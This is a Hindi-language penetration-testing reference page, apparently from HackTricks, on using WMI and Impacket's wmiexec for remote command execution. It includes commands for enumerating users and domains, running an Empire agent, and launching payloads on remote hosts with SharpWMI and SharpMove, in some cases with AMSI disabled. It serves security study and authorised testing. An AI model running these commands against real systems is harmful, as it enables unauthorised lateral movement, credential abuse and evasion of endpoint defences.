# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>यह कैसे काम करता है—व्याख्या

WMI का उपयोग करके उन होस्ट पर प्रक्रियाएँ शुरू की जा सकती हैं जहाँ उपयोगकर्ता नाम और पासवर्ड या हैश में से कोई एक ज्ञात हो। Wmiexec WMI का उपयोग करके कमांड चलाता है और अर्ध-इंटरैक्टिव शेल का अनुभव देता है।

**dcomexec.py:** अलग-अलग DCOM एंडपॉइंट का उपयोग करके, यह स्क्रिप्ट `wmiexec.py` जैसा अर्ध-इंटरैक्टिव शेल उपलब्ध कराती है। चुना गया `-object` मान एंडपॉइंट चुनता है; समर्थित ऑब्जेक्ट में `MMC20.Application`, `ShellWindows` और `ShellBrowserWindow` शामिल हैं। इनमें से आख़िरी वाला मूल वॉकथ्रू में दिखाई गई Shell Browser Window तकनीक उपलब्ध कराता है।<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Impacket से WMI आउटपुट प्राप्त करना

`wmiexec.py` दिए गए व्यवस्थापक खाते के तहत DCOM/WMI के माध्यम से `Win32_Process.Create` को कॉल करता है। डिफ़ॉल्ट रूप से, यह stdout और stderr को एक अस्थायी फ़ाइल में रीडायरेक्ट करता है, जिसका नाम `__` से शुरू होता है और उसके बाद टाइमस्टैम्प आता है। यह फ़ाइल लक्ष्य के `ADMIN$` शेयर में होती है। स्क्रिप्ट इसे SMB के माध्यम से पढ़ती है और फिर हटा देती है। इसलिए, आउटपुट प्राप्त करने के लिए DCOM एक्सेस के साथ-साथ ऐसे शेयर की ज़रूरत होती है जिसमें रिमोट प्रक्रिया लिख सके और जिसे SMB के माध्यम से पढ़ा जा सके। `-share` विकल्प से कोई दूसरा आउटपुट शेयर चुना जा सकता है; `-nooutput` SMB कनेक्शन बनाए या आउटपुट प्राप्त किए बिना कमांड चलाता है।<sup>[[4]](#references)</sup>

इसलिए, `ADMIN$` में देखी गई `__` फ़ाइल स्टेज किए गए एक्ज़ीक्यूटेबल के बजाय अस्थायी कमांड-परिणाम आर्टिफ़ैक्ट हो सकती है।<sup>[[4]](#references)[[5]](#references)</sup> रिपोर्ट किए गए मामले में DCOM/CIM के माध्यम से चलाए गए कमांड के लिए [स्टेजिंग और वापसी हेतु Windows Registry मान](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return) का अलग से उपयोग किया गया था; यह `wmiexec.py` का डिफ़ॉल्ट SMB आउटपुट पथ नहीं है।<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>WMI की मूल बातें

### <span class="translation-source-anchor" id="namespace"></span>नेमस्पेस

डायरेक्टरी जैसी पदानुक्रमित संरचना में व्यवस्थित, WMI का शीर्ष-स्तरीय कंटेनर \root है, जिसके अंतर्गत अतिरिक्त डायरेक्टरियाँ व्यवस्थित होती हैं, जिन्हें नेमस्पेस कहा जाता है।<sup>[[1]](#references)</sup>
नेमस्पेस सूचीबद्ध करने के कमांड:

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

किसी नेमस्पेस के भीतर की क्लासों को इस तरह सूचीबद्ध किया जा सकता है:

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### <span class="translation-source-anchor" id="classes"></span>**क्लासें**

win32_process जैसे WMI क्लास का नाम और वह जिस namespace में मौजूद है, जानना किसी भी WMI ऑपरेशन के लिए महत्वपूर्ण है।
`win32` से शुरू होने वाली क्लासों की सूची बनाने के कमांड:

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

क्लास को invoke करना:

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>विधियाँ

WMI क्लासों की विधियाँ, जो एक या अधिक निष्पादन योग्य फ़ंक्शन होती हैं, निष्पादित की जा सकती हैं।

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>WMI एन्यूमरेशन

### <span class="translation-source-anchor" id="wmi-service-status"></span>WMI सेवा की स्थिति

WMI सेवा चालू है या नहीं, इसकी पुष्टि करने के लिए कमांड:

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>सिस्टम और प्रक्रिया संबंधी जानकारी

WMI के माध्यम से सिस्टम और प्रक्रिया संबंधी जानकारी एकत्र करना:

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

हमलावरों के लिए, WMI सिस्टमों या डोमेन के बारे में संवेदनशील डेटा का पता लगाने और उसकी सूची बनाने का एक शक्तिशाली उपकरण है।<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

WMI से विशिष्ट जानकारी, जैसे स्थानीय admins या लॉग-इन उपयोगकर्ताओं की, सावधानीपूर्वक कमांड तैयार करके दूरस्थ रूप से क्वेरी करना संभव है।

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**मैन्युअल दूरस्थ WMI क्वेरी करना**

विशिष्ट WMI क्वेरी के ज़रिए किसी दूरस्थ मशीन पर स्थानीय admins और लॉग-इन उपयोगकर्ताओं की गुप्त रूप से पहचान की जा सकती है। `wmic` एक टेक्स्ट फ़ाइल से कमांड पढ़कर उन्हें एक साथ कई नोड्स पर निष्पादित करने का भी समर्थन करता है।<sup>[[1]](#references)</sup>

WMI के ज़रिए किसी प्रक्रिया को दूरस्थ रूप से निष्पादित करने के लिए—जैसे कि Empire agent को तैनात करना—निम्न कमांड संरचना का उपयोग किया जाता है। सफल निष्पादन का संकेत रिटर्न वैल्यू "0" से मिलता है:<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

यह प्रक्रिया दूरस्थ निष्पादन और सिस्टम गणना के लिए WMI की क्षमता दर्शाती है, और सिस्टम प्रशासन तथा पेनेट्रेशन टेस्टिंग—दोनों के लिए इसकी उपयोगिता पर प्रकाश डालती है।

## <span class="translation-source-anchor" id="automatic-tools"></span>स्वचालित टूल

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- आप **Impacket's `wmiexec`** का भी उपयोग कर सकते हैं।


## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [क्रेडेंशियल्स का उपयोग करके Windows मशीनों पर नियंत्रण पाना - भाग 3 (WMI और WinRM)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket – dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Impacket टूल किट के लिए शुरुआती मार्गदर्शिका, भाग 1 – Hacking Articles (Internet Archive)](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket – wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender – 3AM ने यूरोपीय स्कूलों को निशाना बनाया](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
